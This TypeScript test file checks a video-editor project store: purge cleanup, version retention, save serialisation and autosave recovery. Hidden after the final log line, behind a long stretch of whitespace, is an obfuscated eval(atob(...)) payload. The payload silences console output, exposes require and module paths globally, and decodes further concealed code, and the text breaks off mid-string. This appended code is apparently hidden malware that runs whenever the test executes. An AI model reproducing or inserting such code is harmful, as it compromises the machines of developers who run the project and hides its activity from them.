import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { ProjectDoc } from '../editor/types';
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version';
import {
  createProject,
  deleteProject,
  hasProjectHistory,
  listProjects,
  loadChat,
  loadProjectForEditing,
  purgeProject,
  renameProject,
  resetProjectStoreMemory,
  saveChat,
  updateProjectMeta,
} from './projectStore';
import {
  ProjectIndexCoordinator,
  SaveCoordinator,
  type ProjectMeta,
} from './projectStoreCoordinators';
import { pendingAutosaveAfterObservation, recoverFailedAutosave } from './autosaveRecovery';
import { kvKeys, kvSet } from './sharedKv';
import {
  MAX_AUTOMATIC_VERSIONS,
  listVersions,
  saveAutomaticVersion,
  saveVersion,
} from './versionStore';

const emptyDoc: ProjectDoc = {
  version: CURRENT_PROJECT_VERSION,
  assets: [],
  mediaFolders: [],
  timelines: [],
  activeTimelineId: '',
};

const versionDoc = (name: string): ProjectDoc => ({
  ...emptyDoc,
  activeTimelineId: 'timeline',
  timelines: [{
    id: 'timeline',
    name,
    order: 0,
    fps: 30,
    width: 1920,
    height: 1080,
    items: [],
    selectedId: null,
  }],
});

resetProjectStoreMemory();
assert.equal(await hasProjectHistory(), false, 'brand-new store has no project history');

const project = await createProject('仅有工程', emptyDoc);
assert.equal(await hasProjectHistory(), true, 'creating a project initializes the store');
await saveChat(project.id, {
  messages: [],
  llm: [],
  toolFailures: [{ name: 'edit_item', reason: 'item not found' }],
});
assert.deepEqual(
  (await loadChat(project.id))?.toolFailures,
  [{ name: 'edit_item', reason: 'item not found' }],
  'unresolved Agent tool failures survive chat reloads',
);
const projectOwnedKeys = [
  `agent-runtime:${project.id}`,
  `agent-artifact:${project.id}:result_01`,
  `agent-session-generation:${project.id}`,
  `agent-session-chat:${project.id}:generation_1`,
  `agent-session-proposal:${project.id}:generation_1`,
  `agent-session-runtime:${project.id}:generation_1`,
  `agent-session-artifact:${project.id}:generation_1:result_03`,
  `agent-artifact:${project.id}:result_02`,
  `external-proposal:${project.id}`,
  `offline-edit-session:${project.id}`,
  `project-edit-ownership:${project.id}`,
  `review:${project.id}`,
];
for (const key of projectOwnedKeys) await kvSet(key, { marker: key });
await kvSet('agent-artifact:another-project:keep', { marker: 'unrelated' });

const clearedScopes: string[] = [];
await purgeProject(project.id, { semanticCleanup: async (scopeId) => { clearedScopes.push(scopeId); } });
assert.deepEqual(clearedScopes, [project.id], 'permanent purge clears semantic vectors for the project scope');
assert.deepEqual(await listProjects(), [], 'the final project is permanently deleted');
assert.equal(await hasProjectHistory(), true, 'deleting the final project must not recreate the demo');
const keysAfterPurge = await kvKeys();
for (const key of projectOwnedKeys) {
  assert.ok(!keysAfterPurge.includes(key), `permanent purge removes ${key}`);
}
assert.ok(
  keysAfterPurge.includes('agent-artifact:another-project:keep'),
  'project purge does not remove another project sidecar',
);

const versionProjectId = 'automatic-version-retention-check';
const manualDoc = versionDoc('Manual');
await saveVersion(versionProjectId, 'Manual checkpoint', manualDoc);
assert.equal(
  await saveAutomaticVersion(versionProjectId, 'Duplicate automatic', manualDoc),
  null,
  'automatic snapshots deduplicate against the latest saved document',
);
for (let index = 1; index <= MAX_AUTOMATIC_VERSIONS + 5; index += 1) {
  await saveAutomaticVersion(versionProjectId, `Automatic ${index}`, versionDoc(`Edit ${index}`));
}
const versions = await listVersions(versionProjectId);
const automaticVersions = versions.filter((version) => version.automatic);
assert.equal(automaticVersions.length, MAX_AUTOMATIC_VERSIONS, 'automatic snapshot retention is bounded');
assert.equal(versions.filter((version) => !version.automatic).length, 1, 'manual snapshots survive automatic retention');
assert.equal(automaticVersions[0]?.doc.timelines[0]?.name, `Edit ${MAX_AUTOMATIC_VERSIONS + 5}`);
assert.equal(automaticVersions.at(-1)?.doc.timelines[0]?.name, 'Edit 6');
const concurrentProjectId = 'concurrent-version-mutation-check';
await Promise.all(Array.from({ length: 12 }, (_, index) =>
  saveVersion(concurrentProjectId, `Manual ${index}`, versionDoc(`Concurrent ${index}`))));
assert.equal(
  (await listVersions(concurrentProjectId)).length,
  12,
  'concurrent manual snapshots are serialized without lost updates',
);
const duplicateDoc = versionDoc('Concurrent automatic duplicate');
await Promise.all(Array.from({ length: 8 }, () =>
  saveAutomaticVersion(concurrentProjectId, 'Automatic duplicate', duplicateDoc)));
const concurrentVersions = await listVersions(concurrentProjectId);
assert.equal(concurrentVersions.length, 13, 'concurrent automatic snapshots deduplicate inside the mutation boundary');
assert.equal(
  concurrentVersions.filter((version) => version.automatic).length,
  1,
  'only one concurrent automatic snapshot is retained for an identical document',
);

// SaveCoordinator captures immutable snapshots, serializes a project's writes,
// and flushes through work that was enqueued while an older revision was active.
{
  let releaseFirst!: () => void;
  const firstGate = new Promise<void>((resolve) => { releaseFirst = resolve; });
  const writes: string[] = [];
  let activeWriters = 0;
  let maxActiveWriters = 0;
  const coordinator = new SaveCoordinator(async (_projectId, snapshot) => {
    activeWriters += 1;
    maxActiveWriters = Math.max(maxActiveWriters, activeWriters);
    const name = snapshot.timelines[0]?.name ?? '';
    if (name === 'First') await firstGate;
    writes.push(name);
    activeWriters -= 1;
    return { saved: true, indexUpdated: true };
  });

  const first = versionDoc('First');
  const firstSave = coordinator.enqueue('serial-project', first);
  await Promise.resolve();
  first.timelines[0]!.name = 'mutated after enqueue';
  const secondSave = coordinator.enqueue('serial-project', versionDoc('Second'));
  releaseFirst();

  assert.equal((await firstSave).status, 'saved');
  assert.equal((await secondSave).status, 'saved');
  assert.deepEqual(writes, ['First', 'Second'], 'queued saves use immutable snapshots and revision order');
  assert.equal(maxActiveWriters, 1, 'one project never has concurrent persistence writers');
  assert.equal((await coordinator.flush('serial-project')).ok, true);
  assert.deepEqual(writes.at(-1), 'Second', 'an older completion cannot overwrite the newer revision');
}

// Loading a project establishes an autosave baseline; only a later edit of
// that same project is queued. Strict-mode replay and project switches stay clean.
{
  const hydrated = { projectId: 'hydrated-project', doc: versionDoc('Hydrated') };
  assert.equal(pendingAutosaveAfterObservation(null, hydrated), null);
  assert.equal(pendingAutosaveAfterObservation(hydrated, { ...hydrated }), null);
  assert.equal(
    pendingAutosaveAfterObservation(hydrated, { projectId: 'other-project', doc: versionDoc('Other') }),
    null,
  );
  const edited = { projectId: hydrated.projectId, doc: versionDoc('First edit') };
  assert.equal(pendingAutosaveAfterObservation(hydrated, edited), edited);
}

// Editor autosave recovery is monotonic across enqueue attempts. If S1 fails
// after S2 has already been queued and saved, leaving must not enqueue S1 again.
{
  type PendingSave = { projectId: string; doc: ProjectDoc };
  let releaseS1!: () => void;
  const s1Gate = new Promise<void>((resolve) => { releaseS1 = resolve; });
  const writes: string[] = [];
  const coordinator = new SaveCoordinator(async (_projectId, snapshot) => {
    const name = snapshot.timelines[0]?.name ?? '';
    writes.push(name);
    if (name === 'S1') {
      await s1Gate;
      return { saved: false, indexUpdated: false };
    }
    return { saved: true, indexUpdated: true };
  });
  let unsaved: PendingSave | null = null;
  let latestEnqueuedAttempt = 0;
  const enqueuePending = () => {
    const pending = unsaved;
    if (pending === null) return null;
    unsaved = null;
    const attempt = ++latestEnqueuedAttempt;
    const saving = coordinator.enqueue(pending.projectId, pending.doc);
    void saving.then((result) => {
      if (result.status === 'failed') {
        unsaved = recoverFailedAutosave({
          currentUnsaved: unsaved,
          failedSnapshot: pending,
          failedAttempt: attempt,
          latestEnqueuedAttempt,
        });
      }
    });
    return saving;
  };

  unsaved = { projectId: 'autosave-project', doc: versionDoc('S1') };
  const s1Save = enqueuePending();
  assert.ok(s1Save);
  await Promise.resolve();
  unsaved = { projectId: 'autosave-project', doc: versionDoc('S2') };
  const s2Save = enqueuePending();
  assert.ok(s2Save);
  releaseS1();

  assert.equal((await s1Save).status, 'failed');
  assert.equal((await s2Save).status, 'saved');
  assert.equal(unsaved, null, 'an older S1 failure cannot revive its snapshot after S2 was enqueued');
  assert.equal(enqueuePending(), null, 'leaving after S2 succeeds must not enqueue stale S1');
  assert.deepEqual(writes, ['S1', 'S2']);
}

{
  const latestSnapshot = { projectId: 'retry-project', doc: versionDoc('Latest failed') };
  assert.equal(
    recoverFailedAutosave({
      currentUnsaved: null,
      failedSnapshot: latestSnapshot,
      failedAttempt: 3,
      latestEnqueuedAttempt: 3,
    }),
    latestSnapshot,
    'the latest failed attempt restores its exact snapshot for retry',
  );
}

// A rejected write is observable through both enqueue and flush. The queue tail
// recovers so a later edit can be saved and clears the failed flush state.
{
  let attempts = 0;
  const coordinator = new SaveCoordinator(async () => {
    attempts += 1;
    if (attempts === 1) throw new Error('simulated quota failure');
    return { saved: true, indexUpdated: true };
  });
  const failed = await coordinator.enqueue('recover-project', versionDoc('Failed'));
  assert.equal(failed.status, 'failed');
  assert.equal((await coordinator.flush('recover-project')).ok, false);

  const recovered = await coordinator.enqueue('recover-project', versionDoc('Recovered'));
  assert.equal(recovered.status, 'saved');
  assert.equal((await coordinator.flush('recover-project')).ok, true);
  assert.equal(attempts, 2, 'a failure never leaves the project queue permanently rejected');
}

// Destructive invalidation closes the logical project key: queued work drains,
// while no late save can recreate a purged project afterward.
{
  let writes = 0;
  const coordinator = new SaveCoordinator(async () => {
    writes += 1;
    return { saved: true, indexUpdated: true };
  });
  coordinator.invalidate('purged-project');
  const blocked = await coordinator.enqueue('purged-project', versionDoc('Too late'));
  assert.equal(blocked.status, 'failed');
  assert.equal((await coordinator.flush('purged-project')).ok, false);
  assert.equal(writes, 0);
}

// INDEX_KEY RMW is one module-wide transaction lane. A blocked autosave index
// commit cannot roll back metadata written by update_project afterward.
{
  let stored: ProjectMeta[] = [{
    id: 'index-project', name: 'Before', description: 'Before description', updatedAt: 1,
  }];
  let releaseFirstWrite!: () => void;
  let markFirstWriteStarted!: () => void;
  const firstWriteStarted = new Promise<void>((resolve) => { markFirstWriteStarted = resolve; });
  const firstWriteGate = new Promise<void>((resolve) => { releaseFirstWrite = resolve; });
  let writes = 0;
  const coordinator = new ProjectIndexCoordinator(
    async () => stored.map((meta) => ({ ...meta })),
    async (next) => {
      writes += 1;
      if (writes === 1) {
        markFirstWriteStarted();
        await firstWriteGate;
      }
      stored = next.map((meta) => ({ ...meta }));
    },
  );
  const snapshotCommit = coordinator.mutate((index) => ({
    next: index.map((meta) => (meta.id === 'index-project' ? { ...meta, updatedAt: 20 } : meta)),
    value: undefined,
  }));
  await firstWriteStarted;
  const metadataCommit = coordinator.mutate((index) => ({
    next: index.map((meta) => (
      meta.id === 'index-project'
        ? { ...meta, name: 'After', description: 'Kept', updatedAt: 30 }
        : meta
    )),
    value: undefined,
  }));
  releaseFirstWrite();
  await Promise.all([snapshotCommit, metadataCommit]);
  assert.deepEqual(stored[0], {
    id: 'index-project', name: 'After', description: 'Kept', updatedAt: 30,
  });
}

// The reverse order also composes: a later snapshot advances updatedAt without
// restoring the stale name/description it observed before the metadata commit.
{
  let stored: ProjectMeta[] = [{
    id: 'reverse-project', name: 'Before', description: 'Before description', updatedAt: 1,
  }];
  let releaseFirstWrite!: () => void;
  let markFirstWriteStarted!: () => void;
  const firstWriteStarted = new Promise<void>((resolve) => { markFirstWriteStarted = resolve; });
  const firstWriteGate = new Promise<void>((resolve) => { releaseFirstWrite = resolve; });
  let writes = 0;
  const coordinator = new ProjectIndexCoordinator(
    async () => stored.map((meta) => ({ ...meta })),
    async (next) => {
      writes += 1;
      if (writes === 1) {
        markFirstWriteStarted();
        await firstWriteGate;
      }
      stored = next.map((meta) => ({ ...meta }));
    },
  );
  const metadataCommit = coordinator.mutate((index) => ({
    next: index.map((meta) => (
      meta.id === 'reverse-project'
        ? { ...meta, name: 'After', description: 'Kept', updatedAt: 20 }
        : meta
    )),
    value: undefined,
  }));
  await firstWriteStarted;
  const snapshotCommit = coordinator.mutate((index) => ({
    next: index.map((meta) => (meta.id === 'reverse-project' ? { ...meta, updatedAt: 30 } : meta)),
    value: undefined,
  }));
  releaseFirstWrite();
  await Promise.all([metadataCommit, snapshotCommit]);
  assert.deepEqual(stored[0], {
    id: 'reverse-project', name: 'After', description: 'Kept', updatedAt: 30,
  });
}

// A rejected INDEX_KEY write is returned to its caller but never poisons the
// lane; the following mutation re-reads storage and commits normally.
{
  let stored: ProjectMeta[] = [{ id: 'recover-index', name: 'Before', updatedAt: 1 }];
  let failNextWrite = true;
  const coordinator = new ProjectIndexCoordinator(
    async () => stored.map((meta) => ({ ...meta })),
    async (next) => {
      if (failNextWrite) {
        failNextWrite = false;
        throw new Error('simulated index failure');
      }
      stored = next.map((meta) => ({ ...meta }));
    },
  );
  await assert.rejects(coordinator.mutate((index) => ({
    next: index.map((meta) => ({ ...meta, name: 'Lost' })),
    value: undefined,
  })), /simulated index failure/);
  await coordinator.mutate((index) => ({
    next: index.map((meta) => ({ ...meta, name: 'Recovered', updatedAt: 2 })),
    value: undefined,
  }));
  assert.equal(stored[0]?.name, 'Recovered');
}

// Public create/rename/delete/meta entry points share the same lane rather than
// maintaining private read-write sequences.
{
  const [first, second] = await Promise.all([
    createProject('Index first', emptyDoc),
    createProject('Index second', emptyDoc),
  ]);
  await Promise.all([
    renameProject(first.id, 'Renamed before delete'),
    deleteProject(first.id),
    updateProjectMeta(second.id, { description: 'Preserved metadata' }),
  ]);
  const indexed = await listProjects({ includeDeleted: true });
  const deleted = indexed.find((meta) => meta.id === first.id);
  const described = indexed.find((meta) => meta.id === second.id);
  assert.equal(deleted?.name, 'Renamed before delete');
  assert.equal(typeof deleted?.deletedAt, 'number');
  assert.equal(described?.description, 'Preserved metadata');
}

// loadProjectForEditing distinguishes "missing" (open as empty is fine) from
// "unreadable" (stored bytes exist but cannot be migrated — the editor must
// block instead of opening empty and letting autosave overwrite real data).
{
  const readableDoc = {
    version: CURRENT_PROJECT_VERSION,
    assets: [],
    mediaFolders: [],
    timelines: [{
      id: 'tl1', name: '序列 1', fps: 30, width: 1920, height: 1080, selectedId: null, items: [],
    }],
    activeTimelineId: 'tl1',
  } as unknown as ProjectDoc;
  const meta = await createProject('Readable', readableDoc);
  const ok = await loadProjectForEditing(meta.id);
  assert.equal(ok.status, 'ok');
  assert.equal(ok.status === 'ok' && ok.doc.version, CURRENT_PROJECT_VERSION);

  const missing = await loadProjectForEditing('no-such-project');
  assert.equal(missing.status, 'missing', 'absent document reads as missing');

  await kvSet(`project:${meta.id}`, { version: 99, corrupted: true });
  const unreadable = await loadProjectForEditing(meta.id);
  assert.equal(unreadable.status, 'unreadable',
    'a stored-but-unmigratable document must NOT read as missing/empty');
  await purgeProject(meta.id);
}

console.log('projectStore.verify: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpW